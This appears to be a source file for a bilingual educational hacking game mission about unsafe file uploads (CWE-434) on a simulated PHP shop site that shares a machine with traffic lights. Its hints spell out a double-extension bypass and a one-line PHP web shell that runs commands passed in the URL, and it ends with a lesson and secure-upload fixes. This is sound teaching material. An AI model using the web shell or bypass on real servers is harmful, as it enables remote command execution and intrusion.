import { got, sent } from '../steps';
import { isAxis } from '../common';
import { html, json, notFound, readBody, text } from '../../net/http';
import { sh } from '../../net/sh';
import type { Mission } from '../types';

export const signboard: Mission = {
  id: 'signboard',
  title: { en: 'A picture of the shop', ru: 'Фото вывески' },
  weakness: { name: { en: 'Upload of a file that runs', ru: 'Загрузка исполняемого файла' }, cwe: 434 },
  brief: {
    en: 'Every trader of Polyn may put a picture of their shop on the city map. The site is an old PHP one and lives on the same machine as the lights. Only pictures are taken: the name of the file is looked at very closely.',
    ru: 'Каждый торговец Полыни может добавить на карту города фото своей лавки. Сайт старый, на PHP, и живёт на одной машине со светофорами. Принимают только картинки: имя файла проверяют очень внимательно.',
  },
  known: [
    { en: 'The site: {{curl -i http://shops.polyn.test/}}', ru: 'Сайт: {{curl -i http://shops.polyn.test/}}' },
    { en: 'A picture: {{curl -d "name=shop.png&data=hello" http://shops.polyn.test/upload}}', ru: 'Картинка: {{curl -d "name=shop.png&data=hello" http://shops.polyn.test/upload}}' },
    { en: 'The machine switches lights with {{signalctl set M-25 NS}}', ru: 'Машина переключает светофоры командой {{signalctl set M-25 NS}}' },
  ],
  hints: [
    {
      en: 'Files open at an address of their own: {{http://shops.polyn.test/photos/shop.png}} What will the server do with a file whose name ends in .php? Try to send one: {{curl -d "name=x.php&data=1" http://shops.polyn.test/upload}}',
      ru: 'У файлов есть свой адрес: {{http://shops.polyn.test/photos/shop.png}} А что сделает сервер с файлом, имя которого кончается на .php? Попробуй отправить такой: {{curl -d "name=x.php&data=1" http://shops.polyn.test/upload}}',
      done: got(/the name must contain/),
    },
    {
      en: 'The name has to contain .png, .jpg or .gif. Contain, not end with it. And the web server looks at the very end.',
      ru: 'Имя должно содержать .png, .jpg или .gif. Содержать, а не кончаться на них. А веб-сервер смотрит как раз на конец.',
      done: sent(/\.(png|jpg|gif)\.php/i),
    },
    {
      en: 'A file that runs whatever you write in the address: {{curl -d "name=x.png.php&data=<?php system(\\$_GET[\'c\']); ?>" http://shops.polyn.test/upload}}',
      ru: 'Файл, который выполнит всё, что написать в адресе: {{curl -d "name=x.png.php&data=<?php system(\\$_GET[\'c\']); ?>" http://shops.polyn.test/upload}}',
      done: (a) => sent(/system|exec|passthru/)(a) && got(/Saved/)(a),
    },
    {
      en: '{{curl "http://shops.polyn.test/photos/x.png.php?c=signalctl set M-25 NS"}}',
      ru: '{{curl "http://shops.polyn.test/photos/x.png.php?c=signalctl set M-25 NS"}}',
    },
  ],
  route: ['S0', 'M-25', 'M-19', 'M-20', 'M-21', 'M-22', 'M-23', 'M-24', 'E3'],
  from: { kind: 'warehouse', name: { en: 'Felt store', ru: 'Склад войлока' } },
  to: { kind: 'market', name: { en: 'Carpet row', ru: 'Ковровый ряд' } },
  seed: 5,
  lesson: {
    en: 'The check and the web server read the same name differently, and the folder for pictures was also a folder where scripts run. On a site you may test, try x.png.php, x.pHp, x.phtml, a wrong Content-Type. Then open the file and see whether you get its text or its work.',
    ru: 'Проверка и веб-сервер по-разному прочитали одно имя, а папка для картинок оказалась папкой, где выполняются скрипты. На сайте, который тебе разрешено проверять, попробуй x.png.php, x.pHp, x.phtml, чужой Content-Type. Потом открой файл и посмотри, что придёт: его текст или результат работы.',
  },
  fix: {
    ask: { en: 'How should the pictures be taken?', ru: 'Как принимать картинки?' },
    options: [
      {
        code: `$name = bin2hex(random_bytes(16)) . '.png';
imagepng(imagecreatefromstring($data), "/var/pictures/$name");
# nginx: location /photos/ { root /var/pictures; }   no PHP here`,
        ok: true,
        why: {
          en: 'The name is the server\'s own, the picture is drawn anew so nothing but pixels is left, and in that folder nothing is ever run.',
          ru: 'Имя придумывает сам сервер, картинка рисуется заново, и от файла остаются одни пиксели, а в этой папке вообще ничего не выполняется.',
        },
      },
      {
        code: `if (str_contains($name, '.php')) die('no');`,
        why: {
          en: 'There are .phtml, .phar, .pHp and whatever else the server has been taught to run. A list of bad names is never complete.',
          ru: 'Есть ещё .phtml, .phar, .pHp и всё, что сервер научили выполнять. Список плохих имён никогда не бывает полным.',
        },
      },
      {
        code: `if ($_FILES['f']['type'] !== 'image/png') die('no');`,
        why: { en: 'This type is a line in the request, written by the one who sends it.', ru: 'Этот тип — строчка в запросе, и пишет её отправитель.' },
      },
    ],
  },
  create: () => {
    const files = new Map<string, string>([['bakery.jpg', 'JFIF (a picture of a bakery)']]);
    const php = { 'x-powered-by': 'PHP/7.4', server: 'Apache' };
    return {
      hosts: {
        'shops.polyn.test': (req, ctx) => {
          if (req.path === '/') return html(200, `<h1>Shops of Polyn</h1>\n<img src="/photos/bakery.jpg">\n<!-- POST /upload  name, data -->\n<p>${files.size} pictures</p>`, php);
          if (req.path === '/upload') {
            if (req.method !== 'POST') return json(405, { error: 'use POST' });
            const body = readBody(req) ?? {};
            const name = String(body.name ?? '');
            if (!/^[\w.-]{1,60}$/.test(name)) return text(400, 'name: letters, digits, dots and dashes', php);
            if (!/\.(png|jpe?g|gif)/i.test(name)) return text(400, 'Only pictures: the name must contain .png, .jpg or .gif', php);
            if (files.size >= 60) files.delete([...files.keys()][1]);
            files.set(name, String(body.data ?? '').slice(0, 2000));
            return text(200, `Saved: /photos/${name}`, php);
          }
          const name = /^\/photos\/([\w.-]+)$/.exec(req.path)?.[1];
          const data = name && files.get(name);
          if (data === undefined || !name) return notFound();
          if (!/\.(php\d?|phtml|phar)$/i.test(name)) return text(200, data, { 'content-type': 'image/png' });
          // Good enough for a script of one call.
          const out = data.replace(/<\?(?:php|=)([^]*?)(?:\?>|$)/gi, (_, code: string) => {
            const call = /\b(?:system|passthru|shell_exec|exec)\s*\(\s*(?:\$_(?:GET|REQUEST)\[\s*["']?(\w+)["']?\s*\]|(["'])(.*?)\2)\s*\)/.exec(code);
            if (!call) return /\bphpinfo\(/.test(code) ? 'PHP Version 7.4, disable_functions: none' : '';
            try {
              return sh(call[1] ? (req.query[call[1]] ?? '') : call[3], {
                id: () => 'uid=33(www-data)',
                whoami: () => 'www-data',
                ls: () => [...files.keys()].join('  '),
                echo: (a) => a.join(' '),
                signalctl: ([verb, id = '', axis]) =>
                  verb !== 'set' ? 'usage: signalctl set SIGNAL NS|EW' : isAxis(axis) && ctx.force(id, axis) ? `${id} ${axis}: done` : `signalctl: cannot set ${id} ${axis ?? ''}`,
              });
            } catch (e) {
              return (e as Error).message;
            }
          });
          return html(200, out, php);
        },
      },
    };
  },
};
